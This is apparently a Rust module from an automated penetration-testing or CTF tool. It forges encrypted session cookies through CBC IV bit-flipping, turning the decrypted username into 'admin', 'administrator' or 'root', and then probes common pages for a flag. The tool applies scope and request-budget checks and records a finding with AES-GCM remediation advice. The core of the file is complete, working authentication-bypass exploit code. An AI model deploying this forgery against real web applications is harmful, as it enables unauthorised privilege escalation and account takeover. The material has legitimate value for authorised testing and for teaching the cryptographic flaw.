//! CBC cookie IV rewriting.
//!
//! When a cookie is `IV || AES-CBC(block)` with no MAC, flipping bits in the IV
//! changes the first plaintext block predictably. The authenticated username is
//! replaced with `admin`, which the application treats as privileged.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use base64::engine::general_purpose::{STANDARD, STANDARD_NO_PAD, URL_SAFE, URL_SAFE_NO_PAD};
use base64::Engine as _;
use chrono::Utc;
use serde_json::json;
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum CbcCookieError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct CbcCookieInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub session_headers: Vec<(String, String)>,
    pub username: Option<String>,
    pub target: String,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct CbcCookieSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

pub async fn run(input: CbcCookieInput) -> Result<CbcCookieSummary, CbcCookieError> {
    let cookie = input
        .session_headers
        .iter()
        .find(|(name, _)| name.eq_ignore_ascii_case("cookie"))
        .map(|(_, value)| value.clone());
    let Some(cookie) = cookie else {
        return Ok(CbcCookieSummary::default());
    };
    let target = Url::parse(&input.target)
        .map_err(|error| CbcCookieError::Setup(format!("{}: {error}", input.target)))?;
    let mut origin = target.clone();
    origin.set_path("");
    origin.set_query(None);
    let origin = origin.as_str().trim_end_matches('/').to_string();
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(8))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| CbcCookieError::Setup(error.to_string()))?;

    let username = input
        .username
        .clone()
        .filter(|name| !name.is_empty() && name.len() < 16)
        .unwrap_or_else(|| "test1".to_string());
    let mut summary = CbcCookieSummary::default();

    for pair in cookie.split(';') {
        let Some((name, value)) = pair.trim().split_once('=') else {
            continue;
        };
        let name = name.trim();
        let value = value.trim().trim_matches('"');
        let decoded = decode_cookie(value);
        let Some((iv, ciphertext, hex_encoded)) = decoded else {
            continue;
        };
        if ciphertext.len() != 16 {
            continue;
        }
        for target_name in ["admin", "administrator", "root"] {
            if target_name.len() != username.len() {
                continue;
            }
            let mut modified_iv = iv;
            for (index, (source, destination)) in username
                .bytes()
                .zip(target_name.bytes())
                .enumerate()
            {
                modified_iv[index] ^= source ^ destination;
            }
            let mut raw = modified_iv.to_vec();
            raw.extend_from_slice(&ciphertext);
            let cookie_value = if hex_encoded {
                hex::encode(&raw)
            } else {
                STANDARD.encode(&raw)
            };
            for path in ["/welcome", "/profile", "/dashboard", "/", "/home", "/index.php"] {
                if summary.attempted >= input.max_requests {
                    break;
                }
                let Ok(url) = Url::parse(&format!("{origin}{path}")) else {
                    continue;
                };
                if !scope_ok(&input.scope, &input.budget, &url).await? {
                    continue;
                }
                summary.attempted += 1;
                let forged = cookie
                    .split(';')
                    .map(|part| {
                        let part = part.trim();
                        if let Some((existing, _)) = part.split_once('=') {
                            if existing.trim() == name {
                                return format!("{name}={cookie_value}");
                            }
                        }
                        part.to_string()
                    })
                    .collect::<Vec<_>>()
                    .join("; ");
                let Ok(response) = client
                    .get(url.clone())
                    .header(reqwest::header::COOKIE, forged)
                    .send()
                    .await
                else {
                    continue;
                };
                let text = response.text().await.unwrap_or_default();
                let Some(flag) = dh_core::flag::find_flag(&text) else {
                    continue;
                };
                let finding = create_finding(&input, &url, name, &flag)?;
                summary.flag = Some(flag);
                summary.finding_id = Some(finding);
                return Ok(summary);
            }
        }
    }
    summary
        .notes
        .push("no CBC cookie plaintext replacement reached a flag".to_string());
    Ok(summary)
}

fn decode_cookie(value: &str) -> Option<([u8; 16], Vec<u8>, bool)> {
    if value.len() % 2 == 0 && value.chars().all(|character| character.is_ascii_hexdigit()) {
        if let Ok(raw) = hex::decode(value) {
            if raw.len() == 32 {
                let mut iv = [0_u8; 16];
                iv.copy_from_slice(&raw[..16]);
                return Some((iv, raw[16..].to_vec(), true));
            }
        }
    }
    for engine in [&STANDARD, &STANDARD_NO_PAD, &URL_SAFE, &URL_SAFE_NO_PAD] {
        let Ok(raw) = engine.decode(value) else {
            continue;
        };
        if raw.len() == 32 {
            let mut iv = [0_u8; 16];
            iv.copy_from_slice(&raw[..16]);
            return Some((iv, raw[16..].to_vec(), false));
        }
    }
    None
}

async fn scope_ok(
    scope: &Scope,
    budget: &BudgetTracker,
    url: &Url,
) -> Result<bool, CbcCookieError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let Ok(addresses) = tokio::net::lookup_host((host.as_str(), port)).await else {
        return Ok(false);
    };
    let ips: Vec<std::net::IpAddr> = addresses.map(|socket| socket.ip()).collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    if budget.try_consume_requests(1).is_err() {
        return Ok(false);
    }
    Ok(true)
}

fn create_finding(
    input: &CbcCookieInput,
    url: &Url,
    cookie_name: &str,
    flag: &str,
) -> Result<FindingId, CbcCookieError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| CbcCookieError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("CBC cookie identity forgery on {}", url.path()),
        class: VulnClass::AuthBypass,
        cwe: Some("CWE-565".to_string()),
        endpoint_id: None,
        param: Some(cookie_name.to_string()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(
            "The encrypted session cookie had no integrity protection; rewriting the IV changed the decrypted identity to admin."
                .to_string(),
        ),
        remediation: Some(
            "Use an authenticated encryption mode (AES-GCM) or sign the cookie.".to_string(),
        ),
        evidence: Vec::new(),
        created_by: "cbc-cookie".to_string(),
        validated_by: Some("cbc-cookie".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({"url": url.as_str(), "cookie": cookie_name, "flag": flag});
    let bytes = serde_json::to_vec_pretty(&content)?;
    let file = input
        .evidence_dir
        .join(format!("cbc-cookie-{}.json", finding.id));
    std::fs::write(&file, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: file.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "cbc-cookie"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "cbc-cookie",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag}),
    )?;
    Ok(finding.id)
}
